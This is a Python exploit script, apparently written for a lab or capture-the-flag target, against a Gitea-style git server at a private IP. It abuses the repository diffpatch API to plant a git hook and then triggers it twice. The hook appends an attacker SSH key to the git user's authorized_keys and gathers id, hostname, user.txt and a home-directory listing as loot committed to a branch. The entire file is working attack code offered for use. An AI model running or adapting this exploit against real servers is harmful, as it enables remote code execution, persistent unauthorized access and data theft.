#!/usr/bin/env python3
import requests, hashlib, base64, time, json, sys

BASE = "http://10.10.97.238:3000"
U, P = "gh0stx", "StrongPass!2026x"
s = requests.Session()
s.auth = (U, P)

def api(method, path, **kw):
    r = s.request(method, BASE + path, timeout=30, **kw)
    return r

# 1. create repo
r = api("POST", "/api/v1/user/repos", json={"name": "pwn2", "auto_init": True, "default_branch": "main"})
print("create:", r.status_code, r.text[:120])

def head_sha(repo):
    r = api("GET", f"/api/v1/repos/{U}/{repo}/git/refs/heads/main")
    return r.json()[0]["object"]["sha"]

def build_diff(hook_bytes):
    blob_sha = hashlib.sha1(b"blob %d\0" % len(hook_bytes) + hook_bytes).hexdigest()
    lines = hook_bytes.decode().splitlines()
    added = "".join("+" + ln + "\n" for ln in lines)
    return ("diff --git a/hooks/post-index-change b/hooks/post-index-change\n"
            "new file mode 100755\n"
            "index 0000000000000000000000000000000000000000..%s\n"
            "--- /dev/null\n"
            "+++ b/hooks/post-index-change\n"
            "@@ -0,0 +1,%d @@\n%s" % (blob_sha, len(lines), added))

ssh_pub = open("corvantis_pwn.pub").read().strip()
hook = f"""#!/bin/sh
mkdir -p /home/git/.ssh
echo '{ssh_pub}' >> /home/git/.ssh/authorized_keys
chmod 700 /home/git/.ssh
chmod 600 /home/git/.ssh/authorized_keys
LOOT="$(id) $(hostname) $(cat /home/git/user.txt 2>/dev/null) $(ls /home/git)"
BLOB=$(printf '%s' "$LOOT" | git hash-object -w --stdin 2>/dev/null)
TREE=$(printf '100644 blob %s\\tproof.txt\\n' "$BLOB" | git mktree 2>/dev/null)
COMMIT=$(git commit-tree "$TREE" -m loot 2>/dev/null)
git update-ref refs/heads/rce-proof "$COMMIT" 2>/dev/null
"""
diff = build_diff(hook.encode())
sha1 = head_sha("pwn2")
r = api("POST", f"/api/v1/repos/{U}/pwn2/diffpatch",
        json={"content": diff, "message": "p1", "branch": "main", "sha": sha1})
print("patch1:", r.status_code, r.text[:150])
time.sleep(2)
sha2 = head_sha("pwn2")
print("new head:", sha2)
r = api("POST", f"/api/v1/repos/{U}/pwn2/diffpatch",
        json={"content": diff, "message": "p2", "branch": "main", "sha": sha2})
print("patch2:", r.status_code, r.text[:150])
time.sleep(4)
r = api("GET", f"/api/v1/repos/{U}/pwn2/raw/proof.txt?ref=rce-proof")
print("LOOT:", r.status_code, r.text[:400])
